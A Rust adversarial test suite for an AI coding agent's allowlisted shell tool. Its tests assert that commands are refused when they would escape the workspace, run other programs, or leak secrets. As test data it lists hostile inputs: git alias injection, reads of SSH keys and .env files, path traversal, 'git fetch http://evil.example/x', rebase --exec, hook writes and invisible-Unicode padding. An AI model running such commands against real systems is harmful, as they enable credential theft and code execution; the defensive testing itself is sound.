//! Adversarial tests for allowlist mode: arguments that would steer an
//! allowed program out of the workspace, or into running another program.

use std::path::{Path, PathBuf};
use std::time::Duration;

use anvil_types::shell::split_command;
use serde_json::json;

use super::*;
use crate::provider::types::ToolCall;

/// Why `command` is refused in `root`, through the argument check alone.
fn refusal(root: &Path, command: &str) -> Option<String> {
    shell::argument_refusal(
        &ToolContext::new(root),
        &split_command(command).expect("splits"),
    )
}

/// A project folder and its canonical path.
fn project() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().expect("project");
    std::fs::write(dir.path().join("a.txt"), "inside\n").expect("write");
    let root = std::fs::canonicalize(dir.path()).expect("canonical");
    (dir, root)
}

#[test]
fn git_options_before_the_subcommand_are_refused() {
    let (_dir, root) = project();
    for command in [
        "git -c alias.x=!echo x",
        "git -c core.pager=less log",
        "git -calias.x=!sh x",
        "git --config-env=alias.x=E x",
        "git --config-env alias.x=E x",
        "git -C sub status",
        "git --git-dir=.git status",
        "git --work-tree=. status",
        "git --exec-path=. status",
        "git --namespace=x log",
        "git --super-prefix=x/ status",
        "git --attr-source=HEAD diff",
        "GIT.EXE -c alias.x=!echo x",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(
            reason.contains("before the subcommand"),
            "{command}: {reason}"
        );
    }
    for command in [
        "git status",
        "git --no-pager log -1",
        "git -P diff",
        "git --version",
        "git log -1 --oneline",
        "git diff --text",
        "git diff HEAD~1..HEAD",
        "git log --output-indicator-new=+",
        "git ls-files --others",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}

#[test]
fn git_options_that_write_read_outside_or_run_programs_are_refused() {
    let (_dir, root) = project();
    for command in [
        "git log -1 --output=out.txt",
        "git log --output out.txt",
        "git log --outp=out.txt",
        "git diff --no-index a.txt b.txt",
        "git diff --no-i a.txt b.txt",
        "git diff --ext-diff",
        "git log -p --textconv",
        "git grep -O foo",
        "git grep -Oless foo",
        "git grep --open-files-in-pager=less foo",
        "git format-patch -o patches HEAD~1",
        "git archive -oout.zip HEAD",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git option"), "{command}: {reason}");
    }
}

#[test]
fn arguments_that_reach_outside_the_workspace_are_refused_for_every_program() {
    let (_dir, root) = project();
    let outside = tempfile::tempdir().expect("outside");
    let out = std::fs::canonicalize(outside.path()).expect("canonical");
    let out = out.display().to_string();
    let out = out.strip_prefix(r"\\?\").unwrap_or(&out).to_owned();
    let mut refused = vec![
        "cat ../../secret".to_owned(),
        "cat sub/../../secret".to_owned(),
        "cat ~/.ssh/id_ed25519".to_owned(),
        "cat ~".to_owned(),
        format!("cat \"{out}\""),
        format!("cargo build \"--target-dir={out}\""),
        format!("cc \"-I{out}\" x.c"),
        "git diff --no-index ~/.ssh/id_ed25519 NUL".to_owned(),
        "env KEY=../../x run".to_owned(),
    ];
    refused.extend(
        [
            r"cat C:\Windows\win.ini",
            r"cat \\server\share\x",
            r"git log --output=C:\x",
            r"cat \Windows\win.ini",
        ]
        .map(str::to_owned),
    );
    // An absolute path is refused as written, also when it lies inside
    // the project: a command names its files relative to the root.
    let shown = root.display().to_string();
    let inside = shown.strip_prefix(r"\\?\").unwrap_or(&shown).to_owned();
    refused.push(format!("cat \"{inside}/a.txt\""));
    refused.push(format!("cat \"{shown}\\a.txt\""));
    for command in &refused {
        assert!(refusal(&root, command).is_some(), "{command} was allowed");
    }
    for command in [
        "cat a.txt",
        "cat sub/../a.txt",
        r"cat sub\..\a.txt",
        "cargo test -- --nocapture",
        "git log HEAD~1..HEAD",
        "cat NUL",
        "pytest tests/test_a.py::test_one",
        "cargo test --features=a,b",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}

#[test]
fn every_windows_spelling_of_a_path_outside_the_project_is_refused_as_an_argument() {
    let (_dir, root) = project();
    std::fs::create_dir(root.join("a")).expect("mkdir");
    for argument in [
        // A drive letter, absolute and drive-relative.
        r"C:\x",
        r"c:\X",
        "C:/x",
        "C:x",
        "c:x",
        r"D:..\x",
        // UNC and device paths.
        r"\\server\share\x",
        "//server/share/x",
        r"\\?\C:\x",
        r"\\?\c:\x",
        "//?/C:/x",
        r"\\.\C:\x",
        r"\\.\PhysicalDrive0",
        r"\\?\UNC\server\share\x",
        // Rooted on the current drive.
        "/x",
        r"\x",
        r"\Windows\win.ini",
        // Climbing out.
        r"..\..\x",
        "../../x",
        r"..\x",
        r"a\..\..\x",
        "a/../../x",
        r".\a\..\..\x",
        // The home folder.
        r"~\x",
        "~/x",
        "~",
        r"~other\x",
        // An option that carries the path.
        r"--output=C:\x",
        r"--OUTPUT=c:\x",
        "--output=/x",
        r"--output=..\..\x",
        r"--config=\\server\share\x",
        r"--out=~\x",
        r"-oC:\x",
        r"-o..\..\x",
        r"-I\\server\share",
        "-o/x",
        r"-o~\x",
    ] {
        let command = format!("tool \"{argument}\"");
        assert!(
            refusal(&root, &command).is_some(),
            "`{argument}` was allowed as an argument"
        );
    }
    // An option and its path as two words.
    for command in [
        r"tool --config ..\..\x",
        r"tool --config C:\x",
        r"tool -o \x",
        r"tool sub --output ~\x",
    ] {
        assert!(refusal(&root, command).is_some(), "{command} was allowed");
    }
    for argument in ["x", r"a\x", "a/../x", r".\a\..\x", "--output=a/x", "-oa"] {
        let command = format!("tool \"{argument}\"");
        assert_eq!(refusal(&root, &command), None, "{argument}");
    }
}

#[tokio::test]
async fn a_command_runs_in_the_project_root_and_nothing_in_a_call_moves_it() {
    let (dir, root) = project();
    let outside = tempfile::tempdir().expect("outside");
    let registry = {
        let mut registry = ToolRegistry::with_builtins(Box::new(StaticPrompt(PromptAnswer::Yes)));
        registry.register(Box::new(ShellTool::new(
            crate::test_support::cmd_allowlist(),
        )));
        registry
    };
    let ctx = ToolContext::new(dir.path());
    let name = root
        .file_name()
        .expect("name")
        .to_string_lossy()
        .into_owned();
    // An argument the tool does not have is ignored; there is none for a
    // working folder.
    let call = ToolCall {
        id: "s1".to_owned(),
        name: "shell".to_owned(),
        arguments_json: json!({
            "command": "cmd /d /c cd",
            "cwd": outside.path(),
            "working_directory": outside.path(),
        })
        .to_string(),
    };
    let run = registry.execute(&call, &ctx).await;
    assert_eq!(run.outcome, ToolOutcome::Completed, "{:?}", run.result);
    assert!(
        run.result.content.contains(&name),
        "the command ran in the project root: {}",
        run.result.content
    );
    let schema = ShellTool::new(git_star()).schema().to_string();
    assert!(
        !schema.contains("cwd") && !schema.contains("dir"),
        "{schema}"
    );
    // A command cannot move there either: the folder is an argument that
    // names a path outside the project.
    let out = outside.path().display().to_string();
    let moved = ToolCall {
        id: "s2".to_owned(),
        name: "shell".to_owned(),
        arguments_json: json!({
            "command": format!("cmd /d /c cd \"{out}\""),
        })
        .to_string(),
    };
    let run = registry.execute(&moved, &ctx).await;
    assert_eq!(run.outcome, ToolOutcome::Blocked);
    assert_eq!(
        run.decision,
        Some(Decision::RefusedByPolicy { key: "shell.allow" })
    );
}

#[tokio::test]
async fn git_status_and_git_diff_in_a_real_repository_change_nothing_in_the_git_directory() {
    if !crate::git::available_for_test() {
        return;
    }
    let (dir, _root) = project();
    let git = |args: &[&str]| {
        let done = crate::git::standalone()
            .current_dir(dir.path())
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
            .args(args)
            .output()
            .expect("git runs");
        assert!(
            done.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&done.stderr)
        );
    };
    git(&["init", "-q"]);
    git(&["add", "a.txt"]);
    git(&["commit", "-q", "-m", "first"]);
    // A file whose time stamp differs from the index is what makes a
    // plain `git status` rewrite the index.
    std::thread::sleep(Duration::from_millis(1100));
    std::fs::write(dir.path().join("a.txt"), "inside\n").expect("rewrite");
    std::fs::write(dir.path().join("b.txt"), "new\n").expect("write");

    let mut registry = ToolRegistry::with_builtins(Box::new(StaticPrompt(PromptAnswer::Yes)));
    let list = ShellAllowlist::new(&[
        "git status *".to_owned(),
        "git diff *".to_owned(),
        "git log *".to_owned(),
        "git add *".to_owned(),
    ]);
    registry.register(Box::new(ShellTool::new(list.expect("patterns"))));
    let ctx = ToolContext::new(dir.path());
    for command in ["git status", "git status --short", "git diff", "git log -1"] {
        let call = ToolCall {
            id: "g".to_owned(),
            name: "shell".to_owned(),
            arguments_json: json!({ "command": command }).to_string(),
        };
        let run = registry.execute(&call, &ctx).await;
        assert_eq!(
            run.outcome,
            ToolOutcome::Completed,
            "{command}: {}",
            run.result.content
        );
        assert!(
            run.command_changes.is_empty(),
            "{command} changed {:?}",
            run.command_changes
        );
        assert!(!run.has_violation());
    }
    // A git command that does write the index is seen as one.
    let add = ToolCall {
        id: "g".to_owned(),
        name: "shell".to_owned(),
        arguments_json: json!({ "command": "git add b.txt" }).to_string(),
    };
    let run = registry.execute(&add, &ctx).await;
    assert!(run.has_violation(), "{:?}", run.command_changes);
    assert!(
        run.command_changes
            .iter()
            .any(|change| change.path == ".git/index"),
        "{:?}",
        run.command_changes
    );
}

/// The allowlist `git *`: every git command matches it, so only the
/// argument checks stop one. No policy can hold this pattern.
fn git_star() -> ShellAllowlist {
    ShellAllowlist::unvalidated(&["git *"])
}

/// A registry whose shell tool allows `git *` and whose prompt says yes.
fn git_star_registry() -> ToolRegistry {
    let mut registry = ToolRegistry::with_builtins(Box::new(StaticPrompt(PromptAnswer::Yes)));
    registry.register(Box::new(ShellTool::new(git_star())));
    registry
}

#[tokio::test]
async fn under_git_star_an_alias_cannot_run_and_output_cannot_land_outside() {
    if !crate::git::available_for_test() {
        return;
    }
    let (dir, _root) = project();
    let made = std::process::Command::new("git")
        .args(["init", "-q"])
        .current_dir(dir.path())
        .status()
        .expect("git runs");
    assert!(made.success());
    let outside = tempfile::tempdir().expect("outside");
    let target = outside.path().join("w.txt");
    let ctx = ToolContext::new(dir.path());
    let registry = git_star_registry();
    for command in [
        "git -c alias.x=!echo ALIAS-RAN x".to_owned(),
        "git -c alias.p=push p origin main".to_owned(),
        format!("git log -1 --format=x \"--output={}\"", target.display()),
        "git diff --no-index ~/.ssh/id_ed25519 NUL".to_owned(),
    ] {
        let call = ToolCall {
            id: "a1".to_owned(),
            name: "shell".to_owned(),
            arguments_json: json!({ "command": command }).to_string(),
        };
        let run = registry.execute(&call, &ctx).await;
        assert!(run.result.is_error, "{command}: {}", run.result.content);
        assert!(
            !run.result.content.contains("ALIAS-RAN"),
            "{command}: {}",
            run.result.content
        );
    }
    assert!(!target.exists(), "git wrote outside the workspace");
}

#[tokio::test]
async fn the_one_function_that_starts_commands_refuses_steering_arguments_itself() {
    let (dir, _root) = project();
    let ctx = ToolContext::new(dir.path());
    let list = ShellAllowlist::unvalidated(&["git *", "cat *"]);
    for command in ["git -c alias.x=!echo ALIAS-RAN x", "cat ../../secret"] {
        let run = shell::run_command(&list, &ctx, command, Duration::from_secs(20)).await;
        let error = run.expect_err(command);
        assert_eq!(error.kind(), std::io::ErrorKind::InvalidInput, "{command}");
    }
}

#[test]
fn git_runs_only_listed_subcommands_and_none_that_starts_a_program() {
    let (_dir, root) = project();
    for command in [
        "git rebase --exec calc.exe HEAD~1",
        "git rebase -x calc.exe main",
        "git bisect run calc.exe",
        "git submodule foreach calc.exe",
        "git fetch --upload-pack=calc.exe .",
        "git ls-remote --upload-pack=calc.exe .",
        "git difftool -x calc.exe",
        "git difftool --extcmd=calc.exe",
        "git filter-branch --tree-filter calc.exe",
        "git archive --remote=. --exec=calc.exe HEAD",
        "git config core.pager calc.exe",
        "git worktree add w",
        "git fetch http://evil.example/x",
        "git push origin main",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git"), "{command}: {reason}");
    }
    for command in [
        "git commit -S -m x",
        "git commit --gpg-sign=key -m x",
        "git commit -e -m x",
        "git commit --patch",
        "git add -p",
        "git add --interactive",
        "git add -e a.txt",
        "git checkout -p",
        "git restore --patch a.txt",
        "git stash -p",
        "git branch --edit-description",
        "git cat-file --filters HEAD:a.txt",
        "git show --textconv HEAD:a.txt",
        "git tag v1",
        "git tag -a v1 -m x",
        "git tag -s v1",
        "git tag -d v1",
        "git tag -l -d v1",
        "git log --exec=x",
        "git diff --extcmd=x",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git"), "{command}: {reason}");
    }
    for command in [
        "git status --short",
        "git diff --stat",
        "git log -p -S needle",
        "git show HEAD",
        "git rev-parse HEAD",
        "git ls-files",
        "git blame a.txt",
        "git branch -a",
        "git add a.txt",
        "git commit -m message",
        "git restore a.txt",
        "git switch -c topic",
        "git checkout main",
        "git stash list",
        "git merge-base main HEAD",
        "git describe --tags",
        "git shortlog -sn",
        "git cat-file -p HEAD",
        "git grep -n needle",
        "git tag",
        "git tag -l v*",
        "git tag --list",
        "git --version",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}

#[test]
fn every_argument_the_review_passed_outside_the_project_is_refused() {
    let (_dir, root) = project();
    let outside = tempfile::tempdir().expect("outside");
    std::fs::write(outside.path().join("secret.txt"), "outside\n").expect("write");
    crate::test_support::junction(&root.join("link"), outside.path());
    for command in [
        r"rustc @C:\Windows\Temp\args.rsp",
        "rustc @args.rsp",
        r"dotnet build --output:C:\Windows\Temp\x",
        r"rustc --out-dir:..\..\x main.rs",
        r"type a,..\..\x",
        r"type --override-ini=cache_dir=C:\Windows\Temp\x",
        r#"cargo test --config "build.target-dir='C:/Windows/Temp/x'""#,
        "type file:///C:/Windows/win.ini",
        r"type %TEMP%\x",
        r"type %USERPROFILE%\.ssh\id_rsa",
        r"type $env:TEMP\x",
        r"type link\secret.txt",
        r"type a;..\..\x",
        r"type --include=a.txt,C:\x",
        r"type --path=sub\..\link\secret.txt",
    ] {
        let Ok(argv) = split_command(command) else {
            continue;
        };
        assert!(
            shell::argument_refusal(&ToolContext::new(&root), &argv).is_some(),
            "{command} was allowed"
        );
    }
    for command in [
        "type a.txt",
        "cargo test --features=a,b",
        "pytest tests/test_a.py::test_one",
        "cargo test -- --nocapture",
        "git log HEAD~1..HEAD",
        "tool --define:DEBUG",
        "tool key=value,other=1",
        "tool user@example.com",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}

#[test]
fn an_argument_that_names_a_secret_or_denied_file_is_refused() {
    let (_dir, root) = project();
    let mut ctx = ToolContext::new(&root);
    ctx.workspace.denied =
        workspace::deny_globs(&["*.secret".to_owned(), "private/**".to_owned()]).expect("globs");
    for command in [
        "git show HEAD:.env",
        "git diff -- .env",
        "git log -p -- .env",
        "git show HEAD~2:config/.env.production",
        "git show :.env",
        "git show :0:.env",
        "git cat-file -p HEAD:keys/id_rsa",
        "git log -p -- :(glob)**/.env",
        "git log -p -- :/.env",
        "git log -p -- :!src",
        "git log -p -- :^src",
        "git log -p -- :(exclude)src",
        "git grep password -- **/.env",
        "git diff -- sub/../.env",
        "git blame server.pem",
        "git show HEAD:.git/config",
        "type .env",
        r"type sub\.ENV",
        "type --file=.env",
        "type -f.env",
        "type .ssh/known_hosts",
        r"type .aws\credentials",
        "type a.txt,.npmrc",
        "git show HEAD:db.secret",
        "git diff -- private/notes.txt",
        r"type PRIVATE\deep\x.txt",
    ] {
        // A command that does not even split is refused before this check.
        let refused = split_command(command)
            .map_or(true, |argv| shell::argument_refusal(&ctx, &argv).is_some());
        assert!(refused, "{command} was allowed");
    }
    for command in [
        "git show HEAD:src/main.rs",
        "git diff -- src",
        "git log -p -- docs/ssh.md",
        "type .env.example",
        "git show HEAD:a.txt",
    ] {
        let argv = split_command(command).expect("splits");
        assert_eq!(shell::argument_refusal(&ctx, &argv), None, "{command}");
    }
}

/// The command patterns of `policy.example.toml`, commented ones included.
const EXAMPLE_PATTERNS: &[&str] = &[
    "git status *",
    "git diff *",
    "git log *",
    "git show *",
    "python -m pytest *",
    "ruff check *",
    "cargo test *",
    "npm.cmd test *",
    "dotnet test *",
    "dotnet build *",
];

/// The allowlist a policy with [`EXAMPLE_PATTERNS`] gives.
fn example_allowlist() -> ShellAllowlist {
    let patterns: Vec<String> = EXAMPLE_PATTERNS.iter().map(|p| (*p).to_owned()).collect();
    ShellAllowlist::new(&patterns).expect("the example patterns are valid")
}

/// Why the example allowlist refuses `command`, with everything a policy's
/// command passes through; `None` when it would be put to the person.
fn example_refusal(root: &Path, command: &str) -> Option<String> {
    example_allowlist()
        .checked(&ToolContext::new(root), command)
        .err()
}

/// Runs plain git for a fixture and returns what it printed.
fn fixture_git(dir: &Path, args: &[&str]) -> String {
    let done = std::process::Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
        .args(args)
        .current_dir(dir)
        .output()
        .expect("git runs");
    assert!(
        done.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&done.stderr)
    );
    String::from_utf8_lossy(&done.stdout).into_owned()
}

#[tokio::test]
async fn allowlisted_git_never_prints_the_body_of_a_secret_file() {
    if !crate::git::available_for_test() {
        return;
    }
    let (dir, root) = project();
    let write = |path: &str, text: &str| {
        let full = root.join(path);
        std::fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
        std::fs::write(full, text).expect("write");
    };
    fixture_git(&root, &["init", "-q"]);
    write(".env", "DB_PASSWORD=hunter2-committed\n");
    write("server.pem", "pem-body-committed\n");
    write("deploy/.ENV.production", "TOKEN=nested-committed\n");
    write("keys/id_rsa.pub", "ssh-key-committed\n");
    write("db.vault", "denied-committed\n");
    write("a.txt", "one\n");
    fixture_git(&root, &["add", "-f", "."]);
    fixture_git(&root, &["commit", "-q", "-m", "init"]);
    write(".env", "DB_PASSWORD=hunter2-worktree\n");
    write("db.vault", "denied-worktree\n");
    write("a.txt", "two\n");
    let blob = fixture_git(&root, &["rev-parse", "HEAD:.env"]);
    let blob = blob.trim();
    let tree = fixture_git(&root, &["rev-parse", "HEAD^{tree}"]);
    let tree = tree.trim();
    fixture_git(&root, &["tag", "leak", blob]);
    fixture_git(&root, &["tag", "-a", "-m", "x", "wrapped", blob]);

    let mut registry = ToolRegistry::with_builtins(Box::new(StaticPrompt(PromptAnswer::Yes)));
    let mut patterns: Vec<String> = EXAMPLE_PATTERNS.iter().map(|p| (*p).to_owned()).collect();
    patterns.extend(["git grep *", "git cat-file *", "git stash *"].map(str::to_owned));
    registry.register(Box::new(ShellTool::new(
        ShellAllowlist::new(&patterns).expect("patterns"),
    )));
    let mut ctx = ToolContext::new(dir.path());
    ctx.workspace.denied = workspace::deny_globs(&["*.vault".to_owned()]).expect("globs");
    let run = |command: String| {
        let (registry, ctx) = (&registry, &ctx);
        async move {
            let call = ToolCall {
                id: "g".to_owned(),
                name: "shell".to_owned(),
                arguments_json: json!({ "command": command }).to_string(),
            };
            registry.execute(&call, ctx).await
        }
    };
    let secrets = [
        "hunter2-committed",
        "hunter2-worktree",
        "pem-body-committed",
        "nested-committed",
        "ssh-key-committed",
        "denied-committed",
        "denied-worktree",
    ];
    for command in [
        "git diff".to_owned(),
        "git diff HEAD".to_owned(),
        "git diff --".to_owned(),
        "git diff -- .".to_owned(),
        "git diff -- .en?".to_owned(),
        "git diff -- *".to_owned(),
        "git diff -- [.]env".to_owned(),
        "git log -p".to_owned(),
        "git log -p -- .en?".to_owned(),
        "git log -p --all".to_owned(),
        "git log --raw --no-abbrev".to_owned(),
        "git log -p --full-index".to_owned(),
        "git log -p --binary".to_owned(),
        "git log -p --full-diff -- a.txt".to_owned(),
        "git log -p --follow -- a.txt".to_owned(),
        "git diff --submodule=diff".to_owned(),
        "git grep --recurse-submodules -i committed".to_owned(),
        "git show HEAD".to_owned(),
        "git show".to_owned(),
        "git show --literal-pathspecs HEAD".to_owned(),
        "git --literal-pathspecs show HEAD".to_owned(),
        format!("git show {blob}"),
        format!("git show {}", &blob[..8]),
        format!("git show {tree}"),
        "git show leak".to_owned(),
        "git show wrapped".to_owned(),
        format!("git diff {blob} {blob}"),
        format!("git diff {}..HEAD", &blob[..8]),
        format!("git log --format={blob}"),
        format!("git cat-file -p {blob}"),
        format!("git cat-file blob {blob}"),
        "git cat-file --batch-all-objects --batch".to_owned(),
        "git grep -i committed".to_owned(),
        "git grep -i committed HEAD".to_owned(),
        "git grep -i -e committed -- .".to_owned(),
        "git stash show -p".to_owned(),
        "git stash list -p".to_owned(),
        "git status -v".to_owned(),
    ] {
        let out = run(command.clone()).await;
        for secret in secrets {
            assert!(
                !out.result.content.contains(secret),
                "`{command}` printed {secret}:\n{}",
                out.result.content
            );
        }
    }
    // What is not secret is still shown, so the commands above did run
    // against real content.
    for (command, shown) in [
        ("git diff", "+two"),
        ("git diff -- a.txt", "+two"),
        ("git log -p", "+one"),
        ("git show HEAD", "+one"),
        ("git show HEAD:a.txt", "one"),
        ("git grep -n one HEAD", "a.txt"),
        ("git log -1 --format=%s", "init"),
    ] {
        let out = run(command.to_owned()).await;
        assert_eq!(
            out.outcome,
            ToolOutcome::Completed,
            "{command}: {}",
            out.result.content
        );
        assert!(
            out.result.content.contains(shown),
            "{command}: {}",
            out.result.content
        );
    }
    // A path before `--` is named back with what to write instead.
    let out = run("git diff a.txt".to_owned()).await;
    assert!(
        out.result.is_error && out.result.content.contains("git diff -- a.txt"),
        "{}",
        out.result.content
    );
}

#[test]
fn allowlisted_git_refuses_every_way_to_check_a_signature_before_git_starts() {
    let (_dir, root) = project();
    for command in [
        "git log --show-signature -1",
        "git log -1 --format=%G?%GG",
        "git show --show-signature -s",
        "git show --show-sig -s",
        "git log --pretty=format:%GK",
        "git log --pretty %GS",
        "git log --format=tformat:%h%x09%GF",
    ] {
        // The refusal comes from the check of the words alone: no program
        // has been looked up or started when it is made.
        let reason = example_refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("signature"), "{command}: {reason}");
    }
    for command in ["git log -1 --format=%H", "git show -s --format=%an HEAD"] {
        assert_eq!(example_refusal(&root, command), None, "{command}");
    }
    let verify = split_command("git rev-parse --verify HEAD").expect("splits");
    assert_eq!(
        shell::argument_refusal(&ToolContext::new(&root), &verify),
        None,
        "`--verify` is rev-parse's own option, not an abbreviation"
    );
}

#[test]
fn a_dollar_variable_in_an_argument_is_refused_for_every_program() {
    let (_dir, root) = project();
    for command in [
        r"python -m pytest --junitxml=$TEMP\x\out.xml",
        r"python -m pytest -o cache_dir=$TEMP\anvil_cache",
        "python -m pytest --rootdir=$USERPROFILE",
        "python -m pytest $HOME",
        "cargo test --target-dir=$_x",
        r#"python -m pytest -o "addopts=--junitxml=$TEMP/x.xml""#,
        "git log --format=$HOME",
        "dotnet test -o $Env:TEMP",
    ] {
        let reason = example_refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("variable"), "{command}: {reason}");
    }
    for command in [
        "python -m pytest -k price$",
        "cargo test -- a$1",
        "git log --grep=^fix$",
    ] {
        assert_eq!(example_refusal(&root, command), None, "{command}");
    }
}

#[test]
fn an_argument_that_writes_into_a_git_directory_or_a_protected_path_is_refused() {
    let (_dir, root) = project();
    std::fs::create_dir_all(root.join(".git/hooks")).expect("mkdir");
    std::fs::create_dir_all(root.join("mirror/objects")).expect("mkdir");
    std::fs::create_dir_all(root.join("mirror/refs")).expect("mkdir");
    std::fs::write(root.join("mirror/HEAD"), "ref: refs/heads/main\n").expect("write");
    std::fs::create_dir_all(root.join("logs")).expect("mkdir");
    crate::test_support::junction(&root.join("hooks"), &root.join(".git/hooks"));
    let mut ctx = ToolContext::new(&root);
    ctx.workspace.protected = vec![root.join("logs"), root.join("etc").join("policy.toml")];
    let list = example_allowlist();
    for command in [
        "python -m pytest --junitxml=.git/hooks/pre-commit",
        "ruff check --output-file=.git/HEAD",
        "python -m pytest -c .git/hooks/x.ini",
        r"python -m pytest --junitxml=.GIT\hooks\pre-commit",
        "python -m pytest --junitxml=sub/../.git/hooks/pre-commit",
        "python -m pytest --junitxml=.git/hooks/*",
        "python -m pytest --junitxml=hooks/pre-commit",
        "python -m pytest --junitxml=mirror/hooks/pre-commit",
        "ruff check --output-file=logs/x.jsonl",
        r"ruff check --output-file=LOGS\day\x.jsonl",
        "ruff check --output-file=etc/policy.toml",
    ] {
        let reason = list
            .checked(&ctx, command)
            .expect_err(&format!("{command} allowed"));
        assert!(
            reason.contains("git directory") || reason.contains("policy file"),
            "{command}: {reason}"
        );
    }
    for command in [
        "python -m pytest --junitxml=out/report.xml",
        "ruff check --output-file=.github/report.txt",
    ] {
        assert_eq!(list.checked(&ctx, command).err(), None, "{command}");
    }
}

#[test]
fn arguments_that_set_configuration_or_name_a_program_are_refused() {
    let (_dir, root) = project();
    for (command, why) in [
        (
            r#"cargo test --config "build.rustc-wrapper='calc'""#,
            "--config",
        ),
        (
            r#"cargo test --config=build.rustc-wrapper='calc'"#,
            "--config",
        ),
        (r#"ruff check --config 'line-length = 100'"#, "--config"),
        ("ruff check --config=ruff.toml", "--config"),
        ("dotnet build -p:PreBuildEvent=calc", "MSBuild"),
        ("dotnet build -P:PreBuildEvent=calc", "MSBuild"),
        ("dotnet build -property:PreBuildEvent=calc", "MSBuild"),
        ("dotnet build --property:PreBuildEvent=calc", "MSBuild"),
        ("dotnet test -p:OutDir=x", "MSBuild"),
        ("npm.cmd test --script-shell=calc", "--script-shell"),
        ("npm.cmd test --script-shell calc", "--script-shell"),
        (
            r#"ruff check --select 'cache-dir = "x/\u002e\u002e/out"'"#,
            "escape",
        ),
        (r"python -m pytest -k a\U0000002eb", "escape"),
    ] {
        let reason = example_refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains(why), "{command}: {reason}");
    }
    for command in [
        "cargo test -p anvil-core",
        "python -m pytest -p no:cacheprovider",
        r"python -m pytest src\utils\test_a.py",
        "dotnet test --configuration Release",
        "npm.cmd test -- --watch=false",
    ] {
        assert_eq!(example_refusal(&root, command), None, "{command}");
    }
}

#[test]
fn a_command_with_hidden_or_misleading_text_is_refused() {
    let (_dir, root) = project();
    let spaces = format!("git status{}--evil-tail", " ".repeat(6000));
    let nine = format!("git status{}--short", " ".repeat(9));
    let long = format!("git log --grep={}", "a".repeat(2000));
    for (command, why) in [
        (spaces.as_str(), "2000"),
        (nine.as_str(), "spaces"),
        ("git\tstatus\t--short", "control character"),
        ("git status \u{1b}[2K", "control character"),
        ("git status \u{7f}", "control character"),
        ("git status \u{85}", "control character"),
        ("git status \u{202e}--short", "invisible"),
        ("git status \u{2066}x\u{2069}", "invisible"),
        ("git status \u{200b}--short", "invisible"),
        ("git status \u{feff}", "invisible"),
        ("git status\u{a0}--short", "space"),
        ("git status\u{2028}--short", "space"),
        (long.as_str(), "2000"),
    ] {
        let reason =
            example_refusal(&root, command).unwrap_or_else(|| panic!("{command:?} allowed"));
        assert!(reason.contains(why), "{command:?}: {reason}");
    }
    let eight = format!("git status{}--short", " ".repeat(8));
    assert_eq!(example_refusal(&root, &eight), None);
    assert_eq!(example_refusal(&root, "git log --grep=caf\u{e9}"), None);
}
